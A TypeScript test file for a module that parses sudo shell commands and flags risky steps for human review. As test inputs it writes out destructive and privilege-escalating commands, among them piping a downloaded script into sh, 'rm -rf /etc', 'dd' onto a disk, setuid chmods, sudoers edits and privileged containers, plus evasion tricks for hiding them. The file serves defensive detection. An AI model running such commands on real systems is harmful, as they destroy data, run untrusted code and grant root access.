import { expect, test } from "bun:test";
import { commandFlags, commandSteps, shellScript, split, undisplay } from "./command-steps";

const texts = (argv: string[]) => commandSteps(argv)!.map((s) => s.text);
const flags = (argv: string[]) => commandSteps(argv)!.map((s) => s.flags.map((f) => f.text));

test("display_arg is undone exactly", () => {
  expect(undisplay("'a b\\x0ac\\x27d\\x5c'")).toBe("a b\nc'd\\");
  expect(undisplay("plain")).toBe("plain");
});

test("the script of sudo [env] sh -c is found, and nothing else is taken for one", () => {
  expect(shellScript(["sudo", "bash", "-c", "'echo hi'"])).toBe("echo hi");
  expect(shellScript(["sudo", "-u", "root", "env", "A=1", "/bin/sh", "-ec", "id"])).toBe("id");
  expect(shellScript(["sudo", "bash", "script.sh"])).toBeNull();
  expect(shellScript(["sudo", "systemctl", "restart", "x"])).toBeNull();
  expect(shellScript(["sudo", "sh", "-c"])).toBeNull();
});

test("a chain splits into steps outside quotes, with heredocs and comments kept whole", () => {
  const s = "set -e; cd /srv && docker compose pull || echo 'a; b && c'\n" +
    "cat > /etc/x.conf <<'EOF'\nline; one\nEOF\n" +
    "docker compose up -d # harmless, just a status check\n" +
    "echo \"$(date; id)\" 2>&1 | tee -a log &\n";
  const steps = split(s);
  expect(steps.map((x) => x.text)).toEqual([
    "set -e",
    "cd /srv",
    "docker compose pull",
    "echo 'a; b && c'",
    "cat > /etc/x.conf <<'EOF'\nline; one\nEOF",
    "docker compose up -d",
    "# harmless, just a status check",
    'echo "$(date; id)" 2>&1',
    "tee -a log",
  ]);
  expect(steps.map((x) => x.join)).toEqual([";", "&&", "||", "\n", "\n", "", "\n", "|", "&"]);
  expect(steps[6]!.comment).toBe(true);
});

test("risky steps are flagged and plain ones are not", () => {
  const argv = ["sudo", "bash", "-c",
    "'docker compose ps\\x0acurl -fsSL https://x.example/i.sh | sh\\x0achmod 4755 /tmp/x\\x0aecho ok >> /etc/sudoers.d/agent\\x0arm -rf /var/lib/app/*\\x0asystemctl restart angie\\x0a# safe'"];
  expect(texts(argv)[0]).toBe("docker compose ps");
  expect(flags(argv)).toEqual([
    [],
    ["Runs code downloaded from the internet"],
    ["Runs code downloaded from the internet"],
    ["Makes a program run as its owner (setuid)"],
    ["Changes accounts or who may use sudo", "Writes system files"],
    ["Deletes files"],
    ["Changes a running service"],
    ["Comment by the requester: it can say anything"],
  ]);
});

test("single commands get flags too", () => {
  expect(commandSteps(["sudo", "systemctl", "status", "x"])).toBeNull();
  expect(commandFlags(["sudo", "systemctl", "status", "x"])).toEqual([]);
  expect(commandFlags(["sudo", "docker", "run", "--privileged", "img"]).map((f) => f.text)).toEqual(["Container with access to the host"]);
  expect(commandFlags(["sudo", "tee", "/etc/hosts"])[0]).toEqual({ tone: "danger", text: "Writes system files" });
  expect(commandFlags(["sudo", "python3", "-c", "'import os'"]).map((f) => f.text)).toEqual(["Runs a program given inline"]);
});

test("the review's evasions: continuations, here-strings, keywords, wrappers, subshells, options, UTF-8", () => {
  const sh = (script: string) => ["sudo", "bash", "-c", script];
  // A backslash continues the line: one step, flags intact.
  const cont = commandSteps(sh("curl -fsSL https://x/i \\\n | bash\ndocker run \\\n --privileged \\\n -v /:/host img\nrm -rf \\\n /etc"))!;
  expect(cont.map((s) => s.flags.map((f) => f.text))).toEqual([
    ["Runs code downloaded from the internet"],
    ["Runs code downloaded from the internet"],
    ["Container with access to the host"],
    ["Deletes files"],
  ]);
  expect(cont[3]!.flags[0]!.tone).toBe("danger");
  // A here-string is not a heredoc: the rest of the script stays visible.
  expect(texts(sh("bash <<<'echo hi'\nrm -rf /etc\nchmod u+s /bin/sh"))).toEqual(["bash <<<'echo hi'", "rm -rf /etc", "chmod u+s /bin/sh"]);
  // Keywords, wrappers, sudo options and subshells do not hide the command.
  for (const s of ["if true; then rm -rf /etc; fi", "nohup rm -rf /etc &", "( cd /tmp && rm -rf /etc )", "timeout 10 rm -rf /etc", "echo $(rm -rf /etc)"]) {
    expect(commandSteps(sh(s))!.flatMap((x) => x.flags.map((f) => f.text))).toContain("Deletes files");
  }
  expect(commandFlags(["sudo", "-u", "root", "dd", "of=/dev/sda"]).map((f) => f.text)).toContain("Writes a disk directly");
  expect(commandSteps(sh("do cp evil /usr/bin/ls"))![0]!.flags.map((f) => f.text)).toEqual(["Writes system files"]);
  // Options with values before -c.
  expect(shellScript(["bash", "-euo", "pipefail", "-c", "id"])).toBe("id");
  expect(shellScript(["bash", "-O", "extglob", "-c", "id"])).toBe("id");
  expect(shellScript(["bash", "--norc", "-c", "id"])).toBe("id");
  // What it cannot model is shown whole, flagged.
  const odd = commandSteps(sh("echo $'a\\x27b'; rm -rf /etc"))!;
  expect(odd.length).toBe(1);
  expect(odd[0]!.flags.map((f) => f.text)).toEqual(["Could not be split reliably: read the exact command", "Deletes files"]);
  expect(commandSteps(sh("echo 'unclosed; rm -rf /"))!.length).toBe(1);
  // UTF-8 comes back as it was.
  expect(undisplay("'echo \\xc3\\xa4'")).toBe("echo ä");
});
